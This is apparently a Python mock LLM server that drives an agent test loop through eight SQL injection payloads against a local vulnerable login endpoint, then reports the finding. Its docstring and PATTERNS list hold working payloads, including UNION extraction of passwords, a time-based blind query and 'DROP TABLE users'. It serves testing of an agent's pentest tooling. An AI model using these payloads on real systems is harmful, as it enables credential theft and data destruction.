#!/usr/bin/env python3
"""Mock LLM server driving the Claude-authored agent_core.py ReAct loop
through 8 distinct SQL injection patterns against /login, then a single
aggregate report_finding.

All 8 payloads were manually verified against vulnerable_app.py (SQLite
backend) before being scripted here:

  1. boolean_bypass_string : ' OR '1'='1' --            -> 200, all rows
  2. boolean_bypass_numeric: ' OR 1=1 --                 -> 200, all rows
  3. error_based_paren     : ') OR ('1'='1' --           -> 500, SQL syntax error leaked
  4. union_extraction      : ' UNION SELECT username,password,1 FROM users -- -> 200, plaintext passwords
  5. error_based_quote     : '                           -> 500, SQL syntax error leaked
  6. comment_bypass_admin  : admin' --                   -> 200, admin row only
  7. time_based_blind      : ' OR (SELECT COUNT(*) FROM (WITH RECURSIVE r(x) AS
                              (SELECT 1 UNION ALL SELECT x+1 FROM r WHERE x<8000000)
                              SELECT x FROM r))>0 --     -> 200, but ~1.2s vs ~0.007s baseline
  8. stacked_query_blocked : x'; DROP TABLE users; --    -> 500, generic Flask error page
                              (sqlite3's execute() refuses multiple statements;
                              this raises an UNCAUGHT exception, not the app's
                              own "SQL error: ..." handler -- a different,
                              uncontrolled failure mode worth flagging on its own)

report_finding's evidence is built entirely from the 8 real tool_result
messages the agent sent back, never hard-coded.
"""
import json
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PATTERNS = [
    ("boolean_bypass_string", "' OR '1'='1' --"),
    ("boolean_bypass_numeric", "' OR 1=1 --"),
    ("error_based_paren", "') OR ('1'='1' --"),
    ("union_extraction", "' UNION SELECT username, password, 1 FROM users --"),
    ("error_based_quote", "'"),
    ("comment_bypass_admin", "admin' --"),
    (
        "time_based_blind",
        "' OR (SELECT COUNT(*) FROM (WITH RECURSIVE r(x) AS "
        "(SELECT 1 UNION ALL SELECT x+1 FROM r WHERE x<8000000) "
        "SELECT x FROM r))>0 --",
    ),
    ("stacked_query_blocked", "x'; DROP TABLE users; --"),
]


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        body = self.rfile.read(length)
        req = json.loads(body)
        messages = req.get("messages", [])

        turns_with_tools = sum(1 for m in messages if m.get("role") == "assistant" and m.get("tool_calls"))

        if turns_with_tools < len(PATTERNS):
            label, payload = PATTERNS[turns_with_tools]
            message = {
                "role": "assistant",
                "content": None,
                "tool_calls": [{
                    "id": f"call_{turns_with_tools + 1}",
                    "type": "function",
                    "function": {
                        "name": "http_request",
                        "arguments": json.dumps({
                            "method": "GET",
                            "path": "/login",
                            "params": {"username": payload, "password": "x"},
                        }),
                    },
                }],
            }
        else:
            # Final turn: build the evidence summary from the 8 REAL tool
            # results the agent actually sent back as role:tool messages,
            # in order, matched up with their pattern labels.
            tool_results = [m for m in messages if m.get("role") == "tool"]
            lines = []
            for (label, payload), tm in zip(PATTERNS, tool_results):
                try:
                    parsed = json.loads(tm.get("content", "{}"))
                    status = parsed.get("status_code")
                    body_excerpt = parsed.get("body_excerpt", "")[:160]
                except Exception:
                    status, body_excerpt = None, str(tm.get("content"))
                lines.append(f"[{label}] payload={payload!r} -> HTTP {status}: {body_excerpt!r}")
            evidence = "\n".join(lines)

            message = {
                "role": "assistant",
                "content": None,
                "tool_calls": [{
                    "id": "call_final",
                    "type": "function",
                    "function": {
                        "name": "report_finding",
                        "arguments": json.dumps({
                            "title": "SQL injection in /login — 8 payload patterns confirmed",
                            "severity": "CRITICAL",
                            "evidence": evidence,
                        }),
                    },
                }],
            }

        resp = {
            "id": "mock-1",
            "object": "chat.completion",
            "choices": [{"index": 0, "message": message, "finish_reason": "tool_calls"}],
        }
        data = json.dumps(resp).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8899
    server = ThreadingHTTPServer(("127.0.0.1", port), Handler)
    print(f"mock_llm_server_sqli_8patterns listening on 127.0.0.1:{port}")
    server.serve_forever()
